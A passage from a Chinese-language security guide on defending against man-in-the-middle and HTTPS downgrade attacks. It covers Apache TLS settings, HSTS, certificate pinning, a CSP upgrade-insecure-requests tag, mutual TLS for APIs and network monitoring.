SSLProtocol all -SSLv3 -TLSv1 -TLSv1.1 +TLSv1.2 +TLSv1.3
# 只启用强密码套件
SSLCipherSuite HIGH:!aNULL:!MD5:!RC4
```

## 2. 客户端防御

### 浏览器保护

- 启用HSTS预加载列表
- 使用HTTPS Everywhere扩展
- 保持浏览器更新

### 证书固定

- 应用内置可信证书指纹
- 防止假冒证书攻击

## 3. 开发层面防御

### 安全编码实践

```html
<!-- 在HTML中强制HTTPS -->
<meta http-equiv="Content-Security-Policy" content="upgrade-insecure-requests">
```

### API安全

- 所有API调用强制使用HTTPS
- 实施双向证书验证

## 4. 网络层防御

### 网络监控

- 检测ARP欺骗活动
- 监控异常重定向
- 使用VPN加密所有流量

### 企业防护

- 网络分段隔离
- 入侵检测系统(IDS)
- 安全网关过滤